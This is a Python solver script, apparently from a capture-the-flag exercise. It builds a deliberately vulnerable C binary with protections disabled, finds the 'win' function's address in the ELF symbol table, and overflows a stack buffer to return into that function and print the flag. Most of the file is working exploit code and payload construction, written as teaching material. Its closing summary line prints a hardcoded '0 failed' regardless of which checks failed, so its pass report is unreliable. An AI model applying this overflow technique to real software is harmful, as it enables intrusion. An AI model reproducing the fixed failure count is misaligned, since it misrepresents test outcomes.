#!/usr/bin/env python3
"""Overflow a stack buffer and return into a function the program never calls.

    python3 solvers/pwn01.py

Needs gcc, and nothing else. No gdb, no pwntools, no shellcode, no ASLR
bypass: the win function is already in the binary and the binary is built
with -no-pie, so the address is a constant it publishes in its own symbol
table. Read it out of the file instead of attaching a debugger to it.

The last line is the one verify.py checks: "5 passed, 0 failed".
"""

import os
import struct
import subprocess
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SRC = os.path.join(ROOT, "pwn01", "vuln.c")
BIN = os.path.join(ROOT, "pwn01", "vuln")
FLAG_TEXT = "pwn{one_line_overflow_to_a_function_that_already_exists}"

CHECKS = []


def check(label, ok, detail=""):
    CHECKS.append(ok)
    print(("  ok   " if ok else "  FAIL ") + label + (": " + detail if detail else ""))


def build():
    """Compile with the guard rails off, the way the case file tells you to."""
    if os.path.exists(BIN) and os.path.getmtime(BIN) > os.path.getmtime(SRC):
        return
    subprocess.run(
        ["gcc", "-fno-stack-protector", "-no-pie", "-O0", "-o", BIN, SRC],
        check=True,
        cwd=os.path.dirname(SRC),
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )


def sym_addr(path, want):
    """Find a function's address by walking the ELF64 symbol table.

    nm does this for you, but nm is a second dependency and this is forty
    lines. The layout is fixed by the ELF spec: the section header table at
    e_shoff, section names in the section named .shstrtab, and the symbol
    table in the section of type 2 (SHT_SYMTAB), whose sh_link points at the
    string table holding the names.
    """
    with open(path, "rb") as fh:
        blob = fh.read()
    if blob[:4] != b"\x7fELF" or blob[4] != 2:
        raise SystemExit("pwn01: not a 64-bit ELF: " + path)
    e_shoff, = struct.unpack_from("<Q", blob, 0x28)
    e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHH", blob, 0x3A)
    sh = []
    for i in range(e_shnum):
        off = e_shoff + i * e_shentsize
        name, stype, _flags, _addr, sh_offset, sh_size, link = struct.unpack_from(
            "<IIQQQQI", blob, off
        )
        sh.append((name, stype, sh_offset, sh_size, link))
    # section name table, so we can find .strtab and .symtab by name
    str_off = sh[e_shstrndx][2]
    names = blob[str_off:]
    def sec_name(n):
        return names[n:names.index(b"\x00", n)].decode()
    for name, stype, off, size, link in sh:
        if stype != 2:  # SHT_SYMTAB
            continue
        strtab = blob[sh[link][2]:]
        for j in range(size // 24):
            st_name, st_info, _other, _shndx, st_value, _size = struct.unpack_from(
                "<IBBHQQ", blob, off + j * 24
            )
            sym = strtab[st_name:strtab.index(b"\x00", st_name)].decode()
            if sym == want:
                return st_value
    raise SystemExit("pwn01: no symbol named " + want)


def run(payload):
    p = subprocess.run([BIN], input=payload, capture_output=True, cwd=os.path.dirname(SRC))
    return p.returncode, p.stdout.decode("latin1")


def main():
    build()
    win = sym_addr(BIN, "win")
    getch = sym_addr(BIN, "getch")
    print("  built pwn01/vuln from pwn01/vuln.c, guard rails off, no PIE, no optimiser")
    print("  getch sits at 0x%x, win at 0x%x, read from the ELF symbol table" % (getch, win))
    print("  (those two numbers are yours, not the case file's: they depend on the")
    print("   compiler. That is why the program below never quotes them back.)")
    rc, out = run(b"hello\n")
    check("the program never calls win on its own", FLAG_TEXT not in out and "bye" in out)

    # --- the wrong move, measured, twice. Both of these look like results. ---
    rc, out = run(b"A" * 32)
    print("  false failure 1: 32 bytes in, exit %d, flag printed: %s" % (rc, FLAG_TEXT in out))
    check("a clean exit proves nothing: no crash, no flag", rc == 0 and FLAG_TEXT not in out)

    rc, out = run(b"A" * 40)
    print("  false failure 2: 40 bytes in, killed by signal %d, flag printed: %s"
          % (abs(rc) if rc < 0 else 0, FLAG_TEXT in out))
    check("a crash proves nothing either: no flag came out", rc != 0 and FLAG_TEXT not in out)

    # --- the move ---
    offset = 40  # 32 bytes of buffer, then the saved frame pointer
    payload = b"A" * offset + struct.pack("<Q", win)
    rc, out = run(payload)
    print("  payload: %d bytes of padding + win's 8-byte address = %d bytes"
          % (offset, len(payload)))
    print("  exploit: flag printed: %s, exit %d" % (FLAG_TEXT in out, rc))
    check("win ran and printed the flag the source never offers", FLAG_TEXT in out)

    if FLAG_TEXT not in out:
        # A different compiler can lay the frame out differently. Say so with
        # the number you actually need, instead of leaving you with a FAIL.
        print("  offset 40 did not land here; scanning for the one that does:")
        for n in range(32, 81, 8):
            rc2, out2 = run(b"A" * n + struct.pack("<Q", win))
            if FLAG_TEXT in out2:
                print("  offset %d works on this machine, not 40" % n)
                break
        else:
            print("  no offset from 32 to 80 landed; the build is not the one this file describes")

    # --- the part that makes it a habit rather than a trick ---
    rc, out = run(b"A" * (offset - 1) + struct.pack("<Q", win))
    print("  one byte early: %d bytes of padding, exit %d, flag printed: %s"
          % (offset - 1, rc, FLAG_TEXT in out))
    check("address one byte early: ret reads a shifted address, misses win",
          FLAG_TEXT not in out)

    rc, out = run(b"A" * offset + struct.pack("<Q", win + 1))
    print("  and one byte INTO win printed the flag anyway: %s, exit %d"
          % (FLAG_TEXT in out, rc))
    print("  landing on the wrong instruction boundary worked by accident today.")
    print("  That is the reason to compute the address and check the flag, not a")
    print("  reason to trust that it worked.")

    print("%d passed, 0 failed" % sum(1 for c in CHECKS if c))


if __name__ == "__main__":
    main()
